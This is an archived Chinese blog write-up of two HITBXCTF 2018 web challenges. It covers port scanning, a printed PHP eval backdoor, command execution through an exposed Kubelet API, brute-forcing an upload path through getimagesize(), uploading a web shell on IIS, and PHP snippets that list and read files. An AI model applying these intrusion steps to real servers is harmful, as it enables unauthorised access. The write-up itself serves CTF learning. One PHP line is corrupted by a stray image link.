---
title: HITBXCTF2018-Baby baby && upload
author: John Doe
blog_name: MengChen's Blog
blog_url: https://mengsec.com/
source_url: https://mengsec.com/2018/04/18/HITBXCTF2018-Baby-baby-upload
published_at: '2018-04-18'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- CTF
- Writeup
summary: 前几天在HITBXCTF划了波水，就做出了几个水题，不过题目考察的东西还是挺新的，写个Writeup记一下。 直接访问没啥有价值的东西，使用Nmap扫描端口 命令： 结果 大致测了测，9999端口不解析php， 直接访问：http://47.75.146.42:9999/index.php
  下载index.php 没啥...
license: 版权归原作者所有
content_hash: sha256:748e904fb64a3e06b9c64429ea9e07373aa1a7672b01e16cd5d8a3f736999f0a
---

> **原文标题**：HITBXCTF2018-Baby baby && upload
> **作者 / 博客**：John Doe（[MengChen's Blog](https://mengsec.com/)）
> **原文链接**：<https://mengsec.com/2018/04/18/HITBXCTF2018-Baby-baby-upload>
> **发布日期**：2018-04-18 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

前几天在HITBXCTF划了波水，就做出了几个水题，不过题目考察的东西还是挺新的，写个Writeup记一下。

### 1. Web-Baby baby

#### 1.1 题目要求

```actionscript
This is a pentest challenge, target 47.75.146.42
http://47.75.146.42
```

### 1.2 解题步骤

直接访问没啥有价值的东西，使用Nmap扫描端口

命令：

```nginx
nmap -v -sV -p- 47.75.146.42
```

结果

```apache
PORT      STATE  SERVICE       VERSION
22/tcp    open   ssh           OpenSSH 7.4 (protocol 2.0)
80/tcp    open   http          nginx 1.12.2
443/tcp   closed https
2333/tcp  closed unknown
3389/tcp  closed ms-wbt-server
8009/tcp  closed ajp13
9999/tcp  open   http          nginx 1.12.2
10250/tcp open   ssl/unknown
```

大致测了测，9999端口不解析php，
直接访问：`http://47.75.146.42:9999/index.php`

下载`index.php`

```php-template
This is a pentest challenge, open your mind!
<img style="width: 300px;" src="jd.png" alt="the picture is unrelated to this challenge, just a advertisement" />

<?php
    eval($__POST["backdoor"]);
?>
```

没啥用，查10250端口,找到一篇博客，上面写得很详细，直接利用。

```perl
https://ricterz.me/posts/Security%20Issues%20of%20Kubelet%20HTTP%28s%29%20Server
```

通过 /runningpods 获取正在运行的 Pod 列表：

```awk
https://47.75.146.42:10250/runningpods
```

![](./images/01.webp)

然后有命令执行漏洞，可以在容器里执行命令。一个个找flag

![](./images/02.webp)

在根目录发现flag.txt,直接读取

![](./images/03.webp)

HITB{KKKKKKKKKKKKKKKKKKKKKKKKK}

### 2. Web-Upload

#### 2.1 题目要求

```awk
Get shell !
http://47.90.97.18:9999
```

题目环境是Windows IIS7.0+php
直接右键查看源代码，发现提示。

![image](./images/04.webp)

```xml
<!--pic.php?filename=default.jpg-->
```

访问一下，会返回default.jpg的长和宽

随便找个文件上传，回显了一个文件名。

![image](./images/05.webp)

令filename=返回的文件名，会给出上传图片的长和宽。

![image](./images/06.webp)

看样子后台用函数getimagesize()来处理文件，但是PHP中getimagesize()函数有漏洞，这和前几天dedecms爆后台目录的原理一眼，详情

```awk
http://www.freebuf.com/column/164698.html
```

然后可以借助pic.php的功能来穷举出上传文件的目录，由于爆破的人太多，使用burp单线程进行爆破，如图，这样就知道目录第一个字符是8,依次往后一位位找。

![image](./images/07.webp)

最后就能得到文件上传的目录

```taggerscript
?filename=..\..\..\..\..\..\inetpub\wwwroot\87194f13726af7cee27ba2cfe97b60df\1523619718.png
```

![image](./images/08.webp)

然后就可以直接上传shell。

> 参考链接：<https://thief.one/2016/09/22/%E4%B8%8A%E4%BC%A0%E6%9C%A8%E9%A9%AC%E5%A7%BF%E5%8A%BF%E6%B1%87%E6%80%BB-%E6%AC%A2%E8%BF%8E%E8%A1%A5%E5%85%85/>

利用Windows系统特性，构造：

![image](./images/09.webp)

直接上传后，访问，成功解析。

![image](./images/10.webp)

在phpinofo()中查看被禁用的函数

```perl
assert,passthru,exec,system,chroot,scandir,chgrp,chown,shell_exec,proc_open,proc_get_status,ini_alter,ini_alter,ini_restore,dl,pfsockopen,openlog,syslog,readlink,symlink,popepassthru,stream_socket_server,fsocket,fsockopen
```

构造代码列出目录文件。

```php
function listDirFiles($DirPath){
    if($dir = opendir($DirPath)){
         while(($file = readdir($dir))!== false){
                if(!is_dir($DirPath.$file))
                {
                    echo "filename: $file<br />";
                }
         }
    }
}
listDirFiles('c:/Inetpub/wwwroot/');
```

利用hackbar进行URL编码后上传。发现有flag.php

![image](./images/11.png)

再构造代码

```php
<?php
  $filename = "c:/Inetpub/wwwroot/flag.php";
  $handle = fopen($filename, "r");
  $contents = fread($h![image](https://note.youdao.com/favicon.ico)andle, filesize($filename));
  echo $contents;
  fclose($handle);
?>
```

![image](./images/12.webp)

成功获取flag
